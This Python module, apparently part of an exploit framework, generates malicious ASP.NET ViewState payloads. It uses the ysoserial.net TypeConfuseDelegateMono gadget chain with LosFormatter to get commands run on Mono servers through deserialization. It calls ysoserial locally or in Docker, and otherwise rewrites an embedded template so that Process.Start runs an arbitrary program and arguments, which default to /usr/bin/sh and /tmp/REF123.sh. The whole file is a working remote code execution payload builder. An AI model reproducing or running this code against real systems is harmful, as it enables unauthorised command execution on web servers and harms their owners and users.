#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Mono LosFormatter ViewState gadget generation (ysoserial.net TypeConfuseDelegateMono)."""

from __future__ import annotations

import base64
import os
import shutil
import subprocess
from pathlib import Path
from typing import Optional, Tuple

from lib.protocols.http.aspnet_viewstate import AspNetViewState


class LosFormatterMonoGadget(AspNetViewState):
    """Build LosFormatter __VIEWSTATE blobs for Mono / .NET deserialization chains."""

    YSOSERIAL_GADGET = "TypeConfuseDelegateMono"
    YSOSERIAL_FORMAT = "LosFormatter"
    TEMPLATE_BODY_BYTES = 4096
    TEMPLATE_PROGRAM_RECORD: Tuple[int, str] = (7, "/usr/bin/sh")
    TEMPLATE_ARGS_RECORD: Tuple[int, str] = (6, "/tmp/REF123.sh")
    LOSFORMATTER_TEMPLATE_REL = "data/exploits/dotnet/losformatter_typeconfuse_mono_template.b64"

    @classmethod
    def framework_root(cls) -> Path:
        return Path(__file__).resolve().parents[3]

    def load_losformatter_template_b64(self, template_b64: Optional[str] = None) -> str:
        if template_b64:
            return template_b64.strip()
        path = self.framework_root() / self.LOSFORMATTER_TEMPLATE_REL
        if path.is_file():
            return path.read_text(encoding="ascii").strip()
        raise FileNotFoundError(f"LosFormatter template missing: {path}")

    @staticmethod
    def _losformatter_string_record(index: int, value: str) -> bytes:
        raw = value.encode()
        if len(raw) >= 128:
            raise ValueError("argument too long for fixed LosFormatter template")
        return bytes([6, index, 0, 0, 0, len(raw)]) + raw

    @classmethod
    def _replace_losformatter_string(cls, buf: bytes, index: int, old: str, new: str) -> bytes:
        sig = cls._losformatter_string_record(index, old)
        pos = buf.find(sig)
        if pos < 0:
            raise ValueError(f"template string record not found for object id {index}")
        return buf[:pos] + cls._losformatter_string_record(index, new) + buf[pos + len(sig) :]

    def gen_losformatter_viewstate_from_template(
        self,
        cmd: str,
        *,
        template_b64: Optional[str] = None,
    ) -> str:
        """Rewrite embedded ysoserial template (Process.Start program + args)."""
        fn, _, args = cmd.partition(" ")
        if not fn:
            raise ValueError("empty command")
        tpl = self.load_losformatter_template_b64(template_b64)
        ref = base64.b64decode(tpl)
        hdr, body = ref[:5], ref[5:]
        if len(body) != self.TEMPLATE_BODY_BYTES:
            raise ValueError(f"unexpected template body size: {len(body)}")
        args_id, args_default = self.TEMPLATE_ARGS_RECORD
        prog_id, prog_default = self.TEMPLATE_PROGRAM_RECORD
        body = self._replace_losformatter_string(body, args_id, args_default, args or "")
        body = self._replace_losformatter_string(body, prog_id, prog_default, fn)
        delta = len(body) - self.TEMPLATE_BODY_BYTES
        if delta > 0:
            if body[-delta:] != b"\x00" * delta:
                raise ValueError("cannot trim template (tail is not zero padding)")
            body = body[:-delta]
        elif delta < 0:
            body = body + b"\x00" * (-delta)
        return base64.b64encode(hdr + body).decode("ascii")

    def _try_ysoserial_mono(self, exe: str, cmd: str) -> Optional[str]:
        mono = shutil.which("mono")
        if not mono or not exe or not os.path.isfile(exe):
            return None
        try:
            proc = subprocess.run(
                [
                    mono,
                    exe,
                    "-g",
                    self.YSOSERIAL_GADGET,
                    "-f",
                    self.YSOSERIAL_FORMAT,
                    "--rawcmd",
                    "-c",
                    cmd,
                    "-o",
                    "base64",
                ],
                capture_output=True,
                timeout=90,
                check=False,
            )
        except (OSError, subprocess.TimeoutExpired):
            return None
        out = (proc.stdout or b"").decode("ascii", errors="replace").replace("\n", "").strip()
        return out or None

    def _try_ysoserial_docker(
        self,
        ysoserial_dir: str,
        cmd: str,
        image: str = "mono:latest",
    ) -> Optional[str]:
        docker = shutil.which("docker")
        if not docker or not ysoserial_dir:
            return None
        exe = Path(ysoserial_dir) / "ysoserial.exe"
        if not exe.is_file():
            return None
        gadget = self.YSOSERIAL_GADGET
        fmt = self.YSOSERIAL_FORMAT
        try:
            proc = subprocess.run(
                [
                    docker,
                    "run",
                    "--rm",
                    "-v",
                    f"{ysoserial_dir}:/yso:ro",
                    "-e",
                    f"CMD={cmd}",
                    image,
                    "bash",
                    "-lc",
                    f'mono /yso/ysoserial.exe -g {gadget} -f {fmt} --rawcmd -c "$CMD" -o base64 2>/dev/null',
                ],
                capture_output=True,
                timeout=120,
                check=False,
            )
        except (OSError, subprocess.TimeoutExpired):
            return None
        out = (proc.stdout or b"").decode("ascii", errors="replace").replace("\n", "").strip()
        return out or None

    def gen_losformatter_viewstate(
        self,
        cmd: str,
        *,
        ysoserial: Optional[str] = None,
        ysoserial_dir: Optional[str] = None,
        ysoserial_image: str = "mono:latest",
        template_b64: Optional[str] = None,
    ) -> str:
        ys = (ysoserial or os.environ.get("YSOSERIAL") or "").strip()
        if not ys:
            opt = getattr(self, "ysoserial_path", None)
            if opt is not None:
                ys = str(getattr(opt, "value", opt) or "").strip()
        ydir = (ysoserial_dir or os.environ.get("YSOSERIAL_DIR") or "").strip()
        image = os.environ.get("YSOSERIAL_IMAGE", ysoserial_image)
        for candidate in (
            self._try_ysoserial_mono(ys, cmd),
            self._try_ysoserial_docker(ydir, cmd, image=image),
        ):
            if candidate:
                return candidate
        return self.gen_losformatter_viewstate_from_template(cmd, template_b64=template_b64)